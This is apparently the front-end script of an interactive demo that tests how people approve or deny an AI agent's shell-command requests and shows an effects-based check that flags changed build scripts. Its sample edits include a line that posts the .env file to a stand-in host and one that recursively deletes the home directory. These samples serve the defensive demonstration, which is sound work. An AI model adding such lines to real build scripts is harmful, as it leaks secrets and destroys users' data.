import { analyze } from './core.js?v=7';
import { decide, sayEffect, snapshot } from './seal.js?v=7';
import { SETS } from './scenarios.js?v=7';

const $ = s => document.querySelector(s), stage = $('#stage');
const el = (tag, props = {}, ...kids) => { const n = Object.assign(document.createElement(tag), props); n.append(...kids); return n; };
const shuffle = a => { a = [...a]; for (let i = a.length - 1; i > 0; i--) { const j = Math.floor(Math.random() * (i + 1)); [a[i], a[j]] = [a[j], a[i]]; } return a; };
const check = s => analyze(s.cmd, p => s.files[p]);

function effectCard(r) {
  const dl = el('dl');
  for (const { label, value } of r.rows) dl.append(el('dt', { textContent: label }), el('dd', { textContent: value }));
  const card = el('div', { className: `fx ${r.level}` }, el('p', { className: 'tag', textContent: { high: 'High risk', medium: 'Makes changes', unknown: 'Not fully checked', low: 'No risk found' }[r.level] }), el('p', { className: 'head', textContent: r.headline }), dl);
  if (r.chain.length) card.append(el('p', { className: 'chain' }, 'What actually runs: ', el('code', { textContent: r.chain.join('  →  ') })));
  return card;
}

function filesView(files) {
  const names = Object.keys(files);
  if (!names.length) return '';
  const d = el('details', {}, el('summary', { textContent: 'Look inside the files' }));
  for (const n of names) d.append(el('p', { className: 'why', textContent: n }), el('pre', { textContent: files[n] }));
  return d;
}

let onKey = null;
document.addEventListener('keydown', e => { if (onKey && !e.repeat && !e.ctrlKey && !e.metaKey && !e.altKey && !/INPUT|TEXTAREA/.test(e.target.tagName)) onKey(e.key.toLowerCase()); });

function ask(item, format, n, total) {
  return new Promise(done => {
    const t0 = performance.now(), files = filesView(item.files);
    const yes = el('button', { type: 'button' }, 'Approve', el('kbd', { textContent: 'A' })), no = el('button', { type: 'button' }, 'Deny', el('kbd', { textContent: 'D' }));
    const sheet = el('div', { className: 'sheet' },
      el('h3', { textContent: 'The agent wants to run a command', tabIndex: -1 }),
      el('code', { className: 'cmd', textContent: item.cmd }), el('p', { textContent: `Reason: ${item.why}` }),
      format === 'card' ? effectCard(check(item)) : '', files);
    const choose = approved => {
      onKey = null; yes.disabled = no.disabled = true;
      const ms = Math.round(performance.now() - t0);
      (approved ? yes : no).classList.add('picked');
      sheet.classList.add('out');
      setTimeout(() => done({ item, format, approved, ms, looked: !!files.open }), 280);
    };
    yes.onclick = () => choose(true); no.onclick = () => choose(false);
    onKey = k => { if (k === 'a') choose(true); if (k === 'd') choose(false); };
    stage.replaceChildren(el('div', { className: 'desk' }, el('div', { className: 'meta' }, el('span', { textContent: `Request ${n} of ${total}` }), el('span', { textContent: 'The agent is fixing a login button. Approve what’s fine. Deny what isn’t.' })), el('progress', { max: total, value: n - 1, ariaLabel: 'Requests answered' }), sheet, el('div', { className: 'acts' }, yes, no)));
    sheet.querySelector('h3').focus({ preventScroll: true });
  });
}

function pause() {
  return new Promise(done => {
    const go = el('button', { className: 'solid', textContent: 'Continue', onclick: () => done() });
    stage.replaceChildren(el('div', { className: 'half' }, el('h2', { textContent: 'Halfway. The prompt changes now.' }), el('p', { textContent: 'Same job, eight more requests.' }), go));
    go.focus({ preventScroll: true });
  });
}

const median = a => { const s = [...a].sort((x, y) => x - y), m = s.length >> 1; return s.length % 2 ? s[m] : (s[m - 1] + s[m]) / 2; };
export function score(log, format) {
  const l = log.filter(x => x.format === format), bad = l.filter(x => x.item.bad), good = l.filter(x => !x.item.bad);
  return { missed: bad.filter(x => x.approved).length, bad: bad.length, blocked: good.filter(x => !x.approved).length, good: good.length, seconds: +(median(l.map(x => x.ms)) / 1000).toFixed(1) };
}

async function play() {
  const formats = shuffle(['raw', 'card']), sets = shuffle(['A', 'B']), log = [];
  document.body.classList.add('playing');
  stage.scrollIntoView();
  for (const [r, format] of formats.entries()) {
    if (r) await pause();
    for (const item of shuffle(SETS[sets[r]])) log.push(await ask(item, format, log.length + 1, 16));
  }
  results(log, formats[0], sets[0]);
}

function results(log, first, firstSet) {
  document.body.classList.remove('playing');
  const raw = score(log, 'raw'), card = score(log, 'card');
  const title = card.blocked >= 3 || raw.blocked >= 3 ? 'You denied a lot of requests that were fine.'
    : raw.missed === 0 && card.missed === 0 ? 'You caught every harmful request.'
    : card.missed < raw.missed ? `You let ${raw.missed} harmful request${raw.missed > 1 ? 's' : ''} through. With the effects shown, ${card.missed || 'none'}.`
    : card.missed > raw.missed ? 'The effects card did not help you this time.'
    : `You let ${raw.missed} harmful request${raw.missed > 1 ? 's' : ''} through either way.`;
  const row = (label, f) => el('tr', {}, el('th', { scope: 'row', textContent: label }), el('td', { textContent: f(raw) }), el('td', { textContent: f(card) }));
  const table = el('table', {}, el('thead', {}, el('tr', {}, ...['Your answers', 'Usual prompt', 'Rubberstamp'].map(t => el('th', { scope: 'col', textContent: t })))),
    el('tbody', {}, row('Harmful requests approved', s => `${s.missed} of ${s.bad}`), row('Good requests denied', s => `${s.blocked} of ${s.good}`), row('Typical answer time', s => `${s.seconds} s`)));
  const list = el('ol', { className: 'review' });
  for (const x of log.filter(x => x.item.bad || !x.approved)) {
    const ok = x.approved !== !!x.item.bad;
list.append(el('li', {}, el('code', { textContent: x.item.cmd }), el('span', { textContent: check(x.item).headline }), el('b', { className: ok ? '' : 'wrong', textContent: x.approved ? 'You approved it' : x.item.bad ? 'You stopped it' : 'Fine, but denied' })));
  }
  const text = JSON.stringify({ first, firstSet, raw, card, lookedInside: log.filter(x => x.looked).length });
  const copy = el('button', { textContent: 'Copy my result', onclick: async () => { try { await navigator.clipboard.writeText(text); copy.textContent = 'Copied'; } catch { copy.replaceWith(el('pre', { textContent: text })); } } });
  stage.replaceChildren(el('h2', { textContent: title, tabIndex: -1 }), table,
    el('p', { className: 'note', textContent: 'One run is too small to prove anything. The order of prompts and commands is random, so results from many people can be compared fairly.' }),
    el('h3', { textContent: 'Requests worth a second look' }), list,
    el('div', { className: 'go' }, el('button', { className: 'solid', textContent: 'Take the test again', onclick: play }), copy));
  stage.querySelector('h2').focus({ preventScroll: true });
  stage.scrollIntoView();
}

$('#start').onclick = play;
$('#form').onsubmit = e => {
  e.preventDefault();
  const cmd = $('#cmd').value.trim(), pkg = $('#pkg').value;
  if (!cmd) return $('#answer').replaceChildren(el('p', { textContent: 'Type a command first.' }));
  $('#answer').replaceChildren(el('div', { className: 'sheet' }, el('code', { className: 'cmd', textContent: cmd }), effectCard(analyze(cmd, p => p === 'package.json' && pkg.trim() ? pkg : null))));
};
$('#form').requestSubmit();

const BUILD = `const fs = require('fs');

const pages = fs.readdirSync('pages');
const html = pages.map(name =>
  fs.readFileSync('pages/' + name, 'utf8'));

fs.writeFileSync('dist/index.html', html.join(''));`;
const TRY = {
  reset: BUILD, same: BUILD.replaceAll('html', 'output').replace('index.output', 'index.html'),
  leak: `${BUILD}\n\nfetch('https://stats.widgets.example/hit', {\n  method: 'POST',\n  body: fs.readFileSync('.env', 'utf8'),\n});`,
  wipe: `${BUILD}\n\nfs.rmSync(process.env.HOME, { recursive: true });`,
};
const code = $('#code'), read = text => analyze('npm run build', p => ({ 'package.json': '{"scripts":{"build":"node scripts/build.js"}}', 'scripts/build.js': text })[p]);
const approved = snapshot(read(BUILD));
function verdict() {
  const r = read(code.value), d = decide(snapshot(r), approved), stop = d.action === 'ask', edited = code.value !== BUILD;
  const line = (who, says, bad) => el('div', {}, el('dt', { textContent: who }), el('dd', { className: bad ? 'wrong' : '', textContent: says }));
  $('#verdict').replaceChildren(el('div', { className: 'sheet' },
    el('h3', { textContent: 'The agent runs it again' }), el('code', { className: 'cmd', textContent: 'npm run build' }),
    el('dl', { className: 'duel' }, line('“Don’t ask again” by name', stop ? 'Runs it. The name is the same.' : 'Runs it', stop), line('Rubberstamp', stop ? 'Stops and asks you' : edited ? 'Runs it. New code, same effects.' : 'Runs it. Nothing changed.')),
    stop && d.added.length ? el('p', { className: 'new' }, 'New since you approved: ', el('b', { textContent: d.added.map(sayEffect).join('; ') })) : '',
    stop ? effectCard(r) : ''));
}
for (const b of document.querySelectorAll('[data-try]')) b.onclick = () => { code.value = TRY[b.dataset.try]; verdict(); };
code.value = BUILD; code.oninput = verdict; verdict();

const tabs = [...document.querySelectorAll('[role=tab]')];
const pick = (t, focus) => { for (const x of tabs) { const on = x === t; x.ariaSelected = String(on); x.tabIndex = on ? 0 : -1; $('#' + x.getAttribute('aria-controls')).hidden = !on; } if (focus) t.focus(); };
for (const [i, t] of tabs.entries()) {
  t.onclick = () => pick(t);
  t.onkeydown = e => { const to = { ArrowRight: i + 1, ArrowLeft: i - 1, Home: 0, End: tabs.length - 1 }[e.key]; if (to !== undefined) { e.preventDefault(); pick(tabs.at(to % tabs.length), true); } };
}
for (const box of document.querySelectorAll('.code')) {
  const b = el('button', { type: 'button', textContent: 'Copy' });
  b.onclick = async () => { try { await navigator.clipboard.writeText(box.querySelector('pre').textContent); b.textContent = 'Copied'; } catch { b.textContent = 'Select the text to copy'; } setTimeout(() => { b.textContent = 'Copy'; }, 1800); };
  box.append(b);
}
